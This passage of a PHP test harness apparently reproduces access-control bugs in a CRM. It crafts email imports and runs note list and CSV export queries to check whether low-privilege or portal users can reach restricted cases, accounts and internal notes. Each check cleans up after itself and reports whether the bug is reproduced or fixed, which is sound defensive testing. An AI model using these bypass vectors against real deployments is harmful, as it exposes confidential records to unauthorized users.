                                'Own-Account From-only parent/account link not preserved (got parentType=%s, parentId=%s, accountId=%s; expected Account/%s)',
                                $fromParentType ?? 'null',
                                $fromParentId ?? 'null',
                                $fromAccountId ?? 'null',
                                $ownAccountId,
                            );
                        }
                    }
                }
            }
        } catch (Throwable $e) {
            $posCtrlError = get_class($e) . ': ' . $e->getMessage();
        }

        // Vector 1: import .eml targeting admin's unreadable secret Case via References + [#<number>].
        $secretCaseEml = "From: bug46-probe-sender-{$runToken}@example.test\r\n"
            . "To: bug46-probe-rcpt-{$runToken}@example.test\r\n"
            . "Message-ID: <bug46-secret-case-{$runToken}@example.test>\r\n"
            . "References: <Case/{$secretCaseId}/1700000000/1@espo>\r\n"
            . "Subject: Re: [#{$secretCaseNumber}] Restricted Probe 46\r\n"
            . "Date: Mon, 01 Jan 2024 12:00:00 +0000\r\n"
            . "MIME-Version: 1.0\r\n"
            . "Content-Type: text/plain; charset=UTF-8\r\n"
            . "\r\n"
            . "Restricted secret case probe EML body 46.\r\n";
        $secretCaseAtt = $createEmlAttachment("bug46-secret-case-{$runToken}.eml", $secretCaseEml);

        $v1Blocked = false;
        $v1StatusCode = null;
        $v1UnexpectedResponse = false;
        $v1ImportedParentType = null;
        $v1ImportedParentId = null;
        $v1ImportedAccountId = null;
        $v1ReadParentId = null;
        $v1ReadParentName = null;
        $v1ReadAccountId = null;
        $v1ReadAccountName = null;
        $v1ReadThrewForbidden = false;
        try {
            $v1Resp = $invokePostImportEml($secretCaseAtt->getId());
            $v1StatusCode = $v1Resp['statusCode'];
            if ($v1Resp['statusCode'] === 200 && $v1Resp['emailId'] !== null) {
                $v1EmailId = $v1Resp['emailId'];
                $createdEmailIds[] = $v1EmailId;
                $v1Persisted = $em->getEntityById(Email::ENTITY_TYPE, $v1EmailId);
                if ($v1Persisted !== null) {
                    $v1ImportedParentType = is_string($v1Persisted->get('parentType'))
                        ? $v1Persisted->get('parentType')
                        : null;
                    $v1ImportedParentId = is_string($v1Persisted->get('parentId'))
                        ? $v1Persisted->get('parentId')
                        : null;
                    $v1ImportedAccountId = is_string($v1Persisted->get('accountId'))
                        ? $v1Persisted->get('accountId')
                        : null;
                }

                try {
                    $v1Read = $lowEmailSvc->read($v1EmailId, ReadParams::create())->getEntity();
                    $v1ReadParentId = is_string($v1Read->get('parentId')) ? $v1Read->get('parentId') : null;
                    $v1ReadParentName = is_string($v1Read->get('parentName')) ? $v1Read->get('parentName') : null;
                    $v1ReadAccountId = is_string($v1Read->get('accountId')) ? $v1Read->get('accountId') : null;
                    $v1ReadAccountName = is_string($v1Read->get('accountName')) ? $v1Read->get('accountName') : null;
                } catch (Forbidden) {
                    $v1ReadThrewForbidden = true;
                }
            } else {
                $v1UnexpectedResponse = true;
            }
        } catch (Forbidden|BadRequest) {
            $v1Blocked = true;
        }

        $v1LinkedSecretCase = ($v1ImportedParentType === CaseObj::ENTITY_TYPE && $v1ImportedParentId === $secretCaseId)
            || $v1ImportedAccountId === $secretAccountId;
        $v1ExposedViaRead = !$v1ReadThrewForbidden
            && (
                $v1ReadParentId === $secretCaseId
                || $v1ReadParentName === 'Secret Board Case 46'
                || $v1ReadAccountId === $secretAccountId
                || $v1ReadAccountName === 'Secret Board Account 46'
            );
        $v1Leaked = !$v1Blocked && ($v1LinkedSecretCase || $v1ExposedViaRead);

        // Vector 2: import .eml whose From address resolves to an unreadable Account (Account read=no).
        $secretAcctEml = "From: {$secretAcctEmail}\r\n"
            . "To: bug46-probe-rcpt-{$runToken}@example.test\r\n"
            . "Message-ID: <bug46-secret-acct-{$runToken}@example.test>\r\n"
            . "Subject: Secret Account From-Address Probe 46\r\n"
            . "Date: Mon, 01 Jan 2024 12:00:00 +0000\r\n"
            . "MIME-Version: 1.0\r\n"
            . "Content-Type: text/plain; charset=UTF-8\r\n"
            . "\r\n"
            . "Restricted secret account probe EML body 46.\r\n";
        $secretAcctAtt = $createEmlAttachment("bug46-secret-acct-{$runToken}.eml", $secretAcctEml);

        $v2Blocked = false;
        $v2StatusCode = null;
        $v2UnexpectedResponse = false;
        $v2ImportedParentType = null;
        $v2ImportedParentId = null;
        $v2ImportedAccountId = null;
        $v2ReadParentId = null;
        $v2ReadParentName = null;
        $v2ReadAccountId = null;
        $v2ReadAccountName = null;
        $v2ReadThrewForbidden = false;
        try {
            $v2Resp = $invokePostImportEml($secretAcctAtt->getId());
            $v2StatusCode = $v2Resp['statusCode'];
            if ($v2Resp['statusCode'] === 200 && $v2Resp['emailId'] !== null) {
                $v2EmailId = $v2Resp['emailId'];
                $createdEmailIds[] = $v2EmailId;
                $v2Persisted = $em->getEntityById(Email::ENTITY_TYPE, $v2EmailId);
                if ($v2Persisted !== null) {
                    $v2ImportedParentType = is_string($v2Persisted->get('parentType'))
                        ? $v2Persisted->get('parentType')
                        : null;
                    $v2ImportedParentId = is_string($v2Persisted->get('parentId'))
                        ? $v2Persisted->get('parentId')
                        : null;
                    $v2ImportedAccountId = is_string($v2Persisted->get('accountId'))
                        ? $v2Persisted->get('accountId')
                        : null;
                }

                try {
                    $v2Read = $lowEmailSvc->read($v2EmailId, ReadParams::create())->getEntity();
                    $v2ReadParentId = is_string($v2Read->get('parentId')) ? $v2Read->get('parentId') : null;
                    $v2ReadParentName = is_string($v2Read->get('parentName')) ? $v2Read->get('parentName') : null;
                    $v2ReadAccountId = is_string($v2Read->get('accountId')) ? $v2Read->get('accountId') : null;
                    $v2ReadAccountName = is_string($v2Read->get('accountName')) ? $v2Read->get('accountName') : null;
                } catch (Forbidden) {
                    $v2ReadThrewForbidden = true;
                }
            } else {
                $v2UnexpectedResponse = true;
            }
        } catch (Forbidden|BadRequest) {
            $v2Blocked = true;
        }

        $v2LinkedSecretAcct = ($v2ImportedParentType === Account::ENTITY_TYPE && $v2ImportedParentId === $secretAccountId)
            || $v2ImportedAccountId === $secretAccountId;
        $v2ExposedViaRead = !$v2ReadThrewForbidden
            && (
                $v2ReadParentId === $secretAccountId
                || $v2ReadParentName === 'Secret Board Account 46'
                || $v2ReadAccountId === $secretAccountId
                || $v2ReadAccountName === 'Secret Board Account 46'
            );
        $v2Leaked = !$v2Blocked && ($v2LinkedSecretAcct || $v2ExposedViaRead);
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, &$createdEmailIds): void {
                foreach ($createdEmailIds as $emailId) {
                    $loaded = $em->getEntityById(Email::ENTITY_TYPE, $emailId);
                    if ($loaded !== null) {
                        $em->removeEntity($loaded);
                    }
                }
            },
            static function () use ($em, $fileStorage, &$createdAttachmentIds): void {
                foreach ($createdAttachmentIds as $attId) {
                    $attQuery = $em->getQueryBuilder()
                        ->select()
                        ->from(Attachment::ENTITY_TYPE)
                        ->where(['id' => $attId])
                        ->withDeleted()
                        ->build();
                    $att = $em->getRDBRepositoryByClass(Attachment::class)
                        ->clone($attQuery)
                        ->findOne();
                    if ($att instanceof Attachment) {
                        if (!$att->get('deleted')) {
                            $em->removeEntity($att);
                        }
                        if ($fileStorage->exists($att)) {
                            $fileStorage->unlink($att);
                        }
                    }
                }
            },
            static function () use ($em, $secretCaseId, $ownCaseId): void {
                foreach ([$secretCaseId, $ownCaseId] as $cid) {
                    if ($cid === null) {
                        continue;
                    }
                    $c = $em->getEntityById(CaseObj::ENTITY_TYPE, $cid);
                    if ($c !== null) {
                        $em->removeEntity($c);
                    }
                }
            },
            static function () use ($em, $secretAccountId, $ownAccountId): void {
                foreach ([$secretAccountId, $ownAccountId] as $aid) {
                    if ($aid === null) {
                        continue;
                    }
                    $a = $em->getEntityById(Account::ENTITY_TYPE, $aid);
                    if ($a !== null) {
                        $em->removeEntity($a);
                    }
                }
            },
            static function () use ($em, $lowUserId, $acctOwnUserId): void {
                foreach ([$lowUserId, $acctOwnUserId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $lowUserName, $acctOwnUserName): void {
                foreach ([$lowUserName . '_role', $acctOwnUserName . '_role'] as $roleName) {
                    $role = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $roleName])
                        ->findOne();
                    if ($role !== null) {
                        $em->removeEntity($role);
                    }
                }
            },
        );
    }

    if (!$aclSanityOk || !$posCtrlOk || $v1UnexpectedResponse || $v2UnexpectedResponse) {
        $status = 'ERROR';
    } elseif ($v1Leaked || $v2Leaked) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_46_ID,
        'status' => $status,
        'expected' => 'Low-privilege user imports allowed EML cleanly via PostImportEml::process() (positive control); '
            . 'PostImportEml / ImportEmlService must NOT link imported emails to unreadable Case (References header) '
            . 'or unreadable Account (From address / fillAccount) and must NOT expose restricted '
            . 'parentId/parentName or accountId/accountName via Email read.',
        'actual' => sprintf(
            'aclSanity=%s, posCtrl=%s%s; v1SecretCase[blocked=%s, http=%s, linked=%s, readParentName=%s, readAccountName=%s]; '
            . 'v2SecretAcct[blocked=%s, http=%s, linked=%s, readParentName=%s, readAccountName=%s].',
            $aclSanityOk ? 'YES' : 'NO',
            $posCtrlOk ? 'YES' : 'NO',
            $posCtrlError !== null ? " ({$posCtrlError})" : '',
            $v1Blocked ? 'YES' : 'NO',
            $v1StatusCode !== null ? (string) $v1StatusCode : 'n/a',
            $v1LinkedSecretCase ? 'YES' : 'NO',
            $v1ReadParentName ?? 'null',
            $v1ReadAccountName ?? 'null',
            $v2Blocked ? 'YES' : 'NO',
            $v2StatusCode !== null ? (string) $v2StatusCode : 'n/a',
            $v2LinkedSecretAcct ? 'YES' : 'NO',
            $v2ReadParentName ?? 'null',
            $v2ReadAccountName ?? 'null',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'posCtrlOk' => $posCtrlOk,
            'posCtrlError' => $posCtrlError,
            'posCtrlParentType' => $posCtrlParentType,
            'posCtrlParentId' => $posCtrlParentId,
            'v1Blocked' => $v1Blocked,
            'v1StatusCode' => $v1StatusCode,
            'v1UnexpectedResponse' => $v1UnexpectedResponse,
            'v1ImportedParentType' => $v1ImportedParentType,
            'v1ImportedParentId' => $v1ImportedParentId,
            'v1ImportedAccountId' => $v1ImportedAccountId,
            'v1ReadThrewForbidden' => $v1ReadThrewForbidden,
            'v1ReadParentId' => $v1ReadParentId,
            'v1ReadParentName' => $v1ReadParentName,
            'v1ReadAccountId' => $v1ReadAccountId,
            'v1ReadAccountName' => $v1ReadAccountName,
            'v1Leaked' => $v1Leaked,
            'v2Blocked' => $v2Blocked,
            'v2StatusCode' => $v2StatusCode,
            'v2UnexpectedResponse' => $v2UnexpectedResponse,
            'v2ImportedParentType' => $v2ImportedParentType,
            'v2ImportedParentId' => $v2ImportedParentId,
            'v2ImportedAccountId' => $v2ImportedAccountId,
            'v2ReadThrewForbidden' => $v2ReadThrewForbidden,
            'v2ReadParentId' => $v2ReadParentId,
            'v2ReadParentName' => $v2ReadParentName,
            'v2ReadAccountId' => $v2ReadAccountId,
            'v2ReadAccountName' => $v2ReadAccountName,
            'v2Leaked' => $v2Leaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-47:
 *   `Note` has mandatory `read=own` in both `app/acl.json` and `app/aclPortal.json`, so generic
 *   `GET /Note` (`Record\Service::find()`) and `Export` (`Tools\Export\Service::process('Note')`) apply
 *   only the generic `OnlyOwn` filter (`createdById = $userId`) without enforcing `Note\AccessChecker`
 *   parent-stream ACL or portal `isInternal = false` checks:
 *   - Vector A1: Regular user whose access to a parent `Account` was revoked (reassigned to another team)
 *     is properly denied by `Note Record\Service::read($revokedNoteId)` (`Forbidden`), yet still reads
 *     `$revokedNote` via `Note Record\Service::find()`.
 *   - Vector A2: Same regular user exports `entityType = 'Note'` via `Export\Service::process()` and
 *     extracts `'Confidential Revoked Note 47'` in CSV output.
 *   - Vector B: Portal user is properly denied by `Note Record\Service::read($internalNoteId)` (`Forbidden`),
 *     yet still leaks `isInternal = true` Note via portal `Note Record\Service::find()`.
 *
 * @return array<string, mixed>
 */
function runBug47NoteExportListAndPortalAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_47_ID];
    $password = 'Bug47Pass123!';
    $regUserName = 'repro_bug47_user';
    $portalUserName = 'repro_bug47_portal_user';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    /** @var FileStorageManager $fileStorage */
    $fileStorage = $setupApp->getContainer()->get('fileStorageManager');
    $passwordHash = new PasswordHash($config);

    $teamAId = null;
    $teamBId = null;
    $regUserId = null;
    $acctReadableId = null;
    $acctRevokedId = null;
    $readableNoteId = null;
    $revokedNoteId = null;
    $exportAttachmentId = null;

    $portalAccountId = null;
    $portalContactId = null;
    $portalRoleId = null;
    $portalId = null;
    $portalUserId = null;
    $portalCaseId = null;
    $portalPublicNoteId = null;
    $internalNoteId = null;

    try {
        // --- Vector A setup: regular user in Team A with Account read=team, stream=team, exportPermission=yes ---
        $teamA = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG47 Team Alpha']);
        $teamB = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG47 Team Beta']);
        $teamAId = $teamA->getId();
        $teamBId = $teamB->getId();

        $regUser = reproCreateRegularUserWithRole(
            $setupApp,
            $regUserName,
            $password,
            [
                Account::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_TEAM,
                    Table::ACTION_STREAM => Table::LEVEL_TEAM,
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                'exportPermission' => Table::LEVEL_YES,
            ],
        );
        $regUser->set('teamsIds', [$teamAId]);
        $em->saveEntity($regUser);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($regUser);
        $regUserId = $regUser->getId();

        $acctReadable = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'BUG47 Readable Account',
            'teamsIds' => [$teamAId],
        ]);
        $acctReadableId = $acctReadable->getId();

        $acctRevoked = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'BUG47 Revoked Account',
            'teamsIds' => [$teamAId],
        ]);
        $acctRevokedId = $acctRevoked->getId();

        $readableToken = 'Allowed Readable Note 47';
        $revokedToken = 'Confidential Revoked Note 47';

        $readableNote = $em->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_POST,
            'post' => $readableToken,
            'parentType' => Account::ENTITY_TYPE,
            'parentId' => $acctReadableId,
        ], [SaveOption::CREATED_BY_ID => $regUserId]);
        $readableNoteId = $readableNote->getId();

        $revokedNote = $em->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_POST,
            'post' => $revokedToken,
            'parentType' => Account::ENTITY_TYPE,
            'parentId' => $acctRevokedId,
        ], [SaveOption::CREATED_BY_ID => $regUserId]);
        $revokedNoteId = $revokedNote->getId();

        // Admin reassigns $acctRevoked exclusively to Team B, revoking $regUser's read/stream access.
        $acctRevoked->set('teamsIds', [$teamBId]);
        $em->saveEntity($acctRevoked);

        $regApp = reproBootAuthenticatedApp($applicationParams, $regUserName, $password);
        /** @var ServiceContainer $regServices */
        $regServices = $regApp->getContainer()->get('recordServiceContainer');
        $regNoteSvc = $regServices->get(Note::ENTITY_TYPE);

        // Positive control A: single-record read of $readableNote MUST succeed.
        $regPosCtrlOk = false;
        try {
            $loadedReadable = $regNoteSvc->read($readableNoteId, ReadParams::create())->getEntity();
            $regPosCtrlOk = $loadedReadable->getId() === $readableNoteId
                && $loadedReadable->get('post') === $readableToken;
        } catch (Throwable) {
            $regPosCtrlOk = false;
        }

        // Contrast check A: single-record read of $revokedNote MUST throw Forbidden.
        $regSingleReadRevokedForbidden = false;
        try {
            $regNoteSvc->read($revokedNoteId, ReadParams::create());
        } catch (Forbidden) {
            $regSingleReadRevokedForbidden = true;
        }

        // Defect check A1: GET /Note list (Record\Service::find) must NOT leak $revokedNote,
        // and when permitted (non-Forbidden) MUST return the authorized $readableNoteId.
        $a1ListThrewForbidden = false;
        $a1ListLeaked = false;
        $a1ReadablePresent = false;
        /** @var list<string> $a1ListIds */
        $a1ListIds = [];
        try {
            $noteCol = $regNoteSvc->find(SearchParams::create())->getCollection();
            foreach ($noteCol as $n) {
                $a1ListIds[] = $n->getId();
                if ($n->getId() === $readableNoteId) {
                    $a1ReadablePresent = true;
                }
                if ($n->getId() === $revokedNoteId || $n->get('post') === $revokedToken) {
                    $a1ListLeaked = true;
                }
            }
        } catch (Forbidden) {
            $a1ListThrewForbidden = true;
        }
        $a1PosCtrlOk = $a1ListThrewForbidden || $a1ReadablePresent;

        // Defect check A2: Export entityType=Note must NOT leak $revokedNote,
        // and when permitted (non-Forbidden) MUST include the authorized $readableNoteId.
        /** @var ExportService $exportSvc */
        $exportSvc = $regApp->getInjectableFactory()->create(ExportService::class);
        $a2ExportThrewForbidden = false;
        $a2ExportLeaked = false;
        $a2ExportVerified = false;
        $a2ReadablePresent = false;
        try {
            $exportRes = $exportSvc->process(
                ExportParams::create(Note::ENTITY_TYPE)
                    ->withFormat('csv')
                    ->withAttributeList(['id', 'post']),
                ExportServiceParams::create(),
            );
            $innerRes = $exportRes->getResult();
            if ($innerRes !== null) {
                $exportAttachmentId = $innerRes->getAttachmentId();
                /** @var ?Attachment $exportAtt */
                $exportAtt = $em->getRDBRepositoryByClass(Attachment::class)->getById($exportAttachmentId);
                if ($exportAtt instanceof Attachment && $fileStorage->exists($exportAtt)) {
                    $csvBody = $fileStorage->getContents($exportAtt);
                    $a2ExportVerified = true;
                    $a2ReadablePresent = str_contains($csvBody, $readableNoteId) && str_contains($csvBody, $readableToken);
                    if (str_contains($csvBody, $revokedToken) || str_contains($csvBody, $revokedNoteId)) {
                        $a2ExportLeaked = true;
                    }
                }
            }
        } catch (Forbidden) {
            $a2ExportThrewForbidden = true;
            $a2ExportVerified = true;
        }
        $a2PosCtrlOk = $a2ExportThrewForbidden || $a2ReadablePresent;

        // --- Vector B setup: Portal user with isInternal=true Note on accessible Case ---
        $portalAccount = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG47 Portal Account']);
        $portalAccountId = $portalAccount->getId();

        $portalContact = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug47',
            'lastName' => 'PortalContact',
            'accountId' => $portalAccountId,
        ]);
        $portalContactId = $portalContact->getId();

        $portalRole = $em->createEntity(PortalRole::ENTITY_TYPE, [
            'name' => 'repro_bug47_portal_role',
            'data' => (object) [
                CaseObj::ENTITY_TYPE => (object) [
                    Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                    Table::ACTION_STREAM => PortalTable::LEVEL_ACCOUNT,
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
        ]);
        $portalRoleId = $portalRole->getId();

        $portal = $em->createEntity(Portal::ENTITY_TYPE, [
            'name' => 'BUG47 Portal',
            'isActive' => true,
            'customId' => 'bug47portal',
            'portalRolesIds' => [$portalRoleId],
        ]);
        $portalId = $portal->getId();

        /** @var User $portalUser */
        $portalUser = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => $portalUserName,
            'firstName' => 'Bug47',
            'lastName' => 'PortalUser',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_PORTAL,
            User::FIELD_IS_ACTIVE => true,
            'contactId' => $portalContactId,
            'accountsIds' => [$portalAccountId],
            'portalsIds' => [$portalId],
            'portalRolesIds' => [$portalRoleId],
        ]);
        $portalUserId = $portalUser->getId();

        $portalCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
            'name' => 'BUG47 Portal Case',
            'accountId' => $portalAccountId,
        ]);
        $portalCaseId = $portalCase->getId();

        $portalPublicToken = 'Public Portal Note 47';
        $internalToken = 'Internal Support Secret 47';

        $portalPublicNote = $em->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_POST,
            'post' => $portalPublicToken,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $portalCaseId,
            'isInternal' => false,
        ], [SaveOption::CREATED_BY_ID => $portalUserId]);
        $portalPublicNoteId = $portalPublicNote->getId();

        $internalNote = $em->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_POST,
            'post' => $internalToken,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $portalCaseId,
            'isInternal' => true,
        ], [SaveOption::CREATED_BY_ID => $portalUserId]);
        $internalNoteId = $internalNote->getId();

        $portalApp = reproBootAuthenticatedPortalApp($applicationParams, $portalId, $portalUserName, $password);
        /** @var ServiceContainer $portalServices */
        $portalServices = $portalApp->getContainer()->get('recordServiceContainer');
        $portalNoteSvc = $portalServices->get(Note::ENTITY_TYPE);

        // Positive control B: portal single-record read of public note MUST succeed.
        $portalPosCtrlOk = false;
        try {
            $loadedPortalPublic = $portalNoteSvc->read($portalPublicNoteId, ReadParams::create())->getEntity();
            $portalPosCtrlOk = $loadedPortalPublic->getId() === $portalPublicNoteId
                && $loadedPortalPublic->get('post') === $portalPublicToken;
        } catch (Throwable) {
            $portalPosCtrlOk = false;
        }

        // Contrast check B: portal single-record read of internal note MUST throw Forbidden.
        $portalSingleReadInternalForbidden = false;
        try {
            $portalNoteSvc->read($internalNoteId, ReadParams::create());
        } catch (Forbidden) {
            $portalSingleReadInternalForbidden = true;
        }

        // Defect check B: portal GET /Note list (Record\Service::find) must NOT leak $internalNote,
        // and when permitted (non-Forbidden) MUST return the authorized $portalPublicNoteId.
        $bPortalListThrewForbidden = false;
        $bPortalListLeaked = false;
        $bPortalPublicPresent = false;
        /** @var list<string> $bPortalListIds */
        $bPortalListIds = [];
        try {
            $portalCol = $portalNoteSvc->find(SearchParams::create())->getCollection();
            foreach ($portalCol as $pn) {
                $bPortalListIds[] = $pn->getId();
                if ($pn->getId() === $portalPublicNoteId) {
                    $bPortalPublicPresent = true;
                }
                if ($pn->getId() === $internalNoteId || $pn->get('post') === $internalToken) {
                    $bPortalListLeaked = true;
                }
            }
        } catch (Forbidden) {
            $bPortalListThrewForbidden = true;
        }
        $bPortalListPosCtrlOk = $bPortalListThrewForbidden || $bPortalPublicPresent;
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $fileStorage, $exportAttachmentId): void {
                if ($exportAttachmentId !== null) {
                    $attQuery = $em->getQueryBuilder()
                        ->select()
                        ->from(Attachment::ENTITY_TYPE)
                        ->where(['id' => $exportAttachmentId])
                        ->withDeleted()
                        ->build();
                    $att = $em->getRDBRepositoryByClass(Attachment::class)
                        ->clone($attQuery)
                        ->findOne();
                    if ($att instanceof Attachment) {
                        if (!$att->get('deleted')) {
                            $em->removeEntity($att);
                        }
                        if ($fileStorage->exists($att)) {
                            $fileStorage->unlink($att);
                        }
                    }
                }
            },
            static function () use ($em, $readableNoteId, $revokedNoteId, $portalPublicNoteId, $internalNoteId): void {
                foreach ([$readableNoteId, $revokedNoteId, $portalPublicNoteId, $internalNoteId] as $nid) {
                    if ($nid === null) {
                        continue;
                    }
                    $n = $em->getEntityById(Note::ENTITY_TYPE, $nid);
                    if ($n !== null) {
                        $em->removeEntity($n);
                    }
                }
            },
            static function () use ($em, $portalCaseId): void {
                if ($portalCaseId !== null) {
                    $c = $em->getEntityById(CaseObj::ENTITY_TYPE, $portalCaseId);
                    if ($c !== null) {
                        $em->removeEntity($c);
                    }
                }
            },
            static function () use ($em, $portalUserId, $regUserId): void {
                foreach ([$portalUserId, $regUserId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $portalId, $portalRoleId, $regUserName): void {
                if ($portalId !== null) {
                    $p = $em->getEntityById(Portal::ENTITY_TYPE, $portalId);
                    if ($p !== null) {
                        $em->removeEntity($p);
                    }
                }
                if ($portalRoleId !== null) {
                    $pr = $em->getEntityById(PortalRole::ENTITY_TYPE, $portalRoleId);
                    if ($pr !== null) {
                        $em->removeEntity($pr);
                    }
                }
                $role = $em->getRDBRepositoryByClass(Role::class)
                    ->where(['name' => $regUserName . '_role'])
                    ->findOne();
                if ($role !== null) {
                    $em->removeEntity($role);
                }
            },
            static function () use ($em, $portalContactId, $acctReadableId, $acctRevokedId, $portalAccountId): void {
                if ($portalContactId !== null) {
                    $ct = $em->getEntityById(Contact::ENTITY_TYPE, $portalContactId);
                    if ($ct !== null) {
                        $em->removeEntity($ct);
                    }
                }
                foreach ([$acctReadableId, $acctRevokedId, $portalAccountId] as $aid) {
                    if ($aid === null) {
                        continue;
                    }
                    $a = $em->getEntityById(Account::ENTITY_TYPE, $aid);
                    if ($a !== null) {
                        $em->removeEntity($a);
                    }
                }
            },
            static function () use ($em, $teamAId, $teamBId): void {
                foreach ([$teamAId, $teamBId] as $tid) {
                    if ($tid === null) {
                        continue;
                    }
                    $t = $em->getEntityById(Team::ENTITY_TYPE, $tid);
                    if ($t !== null) {
                        $em->removeEntity($t);
                    }
                }
            },
        );
    }

    if (
        !$regPosCtrlOk
        || !$regSingleReadRevokedForbidden
        || !$portalPosCtrlOk
        || !$portalSingleReadInternalForbidden
        || !$a2ExportVerified
        || !$a1PosCtrlOk
        || !$a2PosCtrlOk
        || !$bPortalListPosCtrlOk
    ) {
        $status = 'ERROR';
    } elseif ($a1ListLeaked || $a2ExportLeaked || $bPortalListLeaked) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_47_ID,
        'status' => $status,
        'expected' => 'Regular and portal single-record reads allow authorized Notes and deny revoked/internal Notes '
            . '(positive controls + contrast checks); Note Record\Service::find() (regular & portal) and '
            . 'Export\Service::process(Note) must preserve authorized Notes when permitted and must NOT leak '
            . 'revoked-parent Notes or portal isInternal Notes.',
        'actual' => sprintf(
            'ctrls(regRead=%s, regDenyRevoked=%s, portalRead=%s, portalDenyInternal=%s); '
            . 'A1_regList[forbidden=%s, ctrlOk=%s, leaked=%s]; A2_export[verified=%s, forbidden=%s, ctrlOk=%s, leaked=%s]; '
            . 'B_portalList[forbidden=%s, ctrlOk=%s, leaked=%s].',
            $regPosCtrlOk ? 'YES' : 'NO',
            $regSingleReadRevokedForbidden ? 'YES' : 'NO',
            $portalPosCtrlOk ? 'YES' : 'NO',
            $portalSingleReadInternalForbidden ? 'YES' : 'NO',
            $a1ListThrewForbidden ? 'YES' : 'NO',
            $a1PosCtrlOk ? 'YES' : 'NO',
            $a1ListLeaked ? 'YES' : 'NO',
            $a2ExportVerified ? 'YES' : 'NO',
            $a2ExportThrewForbidden ? 'YES' : 'NO',
            $a2PosCtrlOk ? 'YES' : 'NO',
            $a2ExportLeaked ? 'YES' : 'NO',
            $bPortalListThrewForbidden ? 'YES' : 'NO',
            $bPortalListPosCtrlOk ? 'YES' : 'NO',
            $bPortalListLeaked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'regPosCtrlOk' => $regPosCtrlOk,
            'regSingleReadRevokedForbidden' => $regSingleReadRevokedForbidden,
            'a1ListThrewForbidden' => $a1ListThrewForbidden,
            'a1ReadablePresent' => $a1ReadablePresent,
            'a1PosCtrlOk' => $a1PosCtrlOk,
            'a1ListIds' => $a1ListIds,
            'a1ListLeaked' => $a1ListLeaked,
            'a2ExportVerified' => $a2ExportVerified,
            'a2ExportThrewForbidden' => $a2ExportThrewForbidden,
            'a2ReadablePresent' => $a2ReadablePresent,
            'a2PosCtrlOk' => $a2PosCtrlOk,
            'a2ExportLeaked' => $a2ExportLeaked,
            'portalPosCtrlOk' => $portalPosCtrlOk,
            'portalSingleReadInternalForbidden' => $portalSingleReadInternalForbidden,
            'bPortalListThrewForbidden' => $bPortalListThrewForbidden,
            'bPortalPublicPresent' => $bPortalPublicPresent,
            'bPortalListPosCtrlOk' => $bPortalListPosCtrlOk,
            'bPortalListIds' => $bPortalListIds,
            'bPortalListLeaked' => $bPortalListLeaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-48:
 *   Email Attachment mutation, link ACL, chunk-upload, and failed-send status bugs:
 *   - Vector A1/A2: Non-editor (`Email edit=no`) directly updates/deletes an Attachment already bound
 *     to an admin's scheduled Email via `Attachment Record\Service::update()/delete()`.
 *   - Vector B1a/B1b: Editor (`Email edit=all`) links an Attachment onto an Email in `Sending` status
 *     (B1a) or an admin's scheduled Draft with a disallowed `from` address (B1b).
 *   - Vector B2a/B2b: Editor links an `isBeingUploaded=true` Attachment onto a scheduled Draft (B2a),
 *     or appends a chunk to an already-bound `isBeingUploaded=true` Attachment via `UploadService::uploadChunk()` (B2b).
 *   - Vector B3a/B3b: Editor updates an Attachment bound to a `Sending` Email (B3a), or mutates
 *     immutable Attachment metadata (`type`, `field`, `role`, `global`) via `Attachment Record\Service::update()` (B3b).
 *   - Vector C: Updating a Draft Email to `status=Sending` when no SMTP is configured throws `NoSmtp`
 *     yet leaves the Email stuck in `status=Sending` in MariaDB instead of reverting to `Draft`.
 *
 * @return array<string, mixed>
 */
function runBug48EmailAttachmentMutationAndLinkAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_48_ID];
    $password = 'Bug48Pass123!';
    $adminUserName = 'repro_bug48_admin';
    $noEditUserName = 'repro_bug48_noedit';
    $editorUserName = 'repro_bug48_editor';
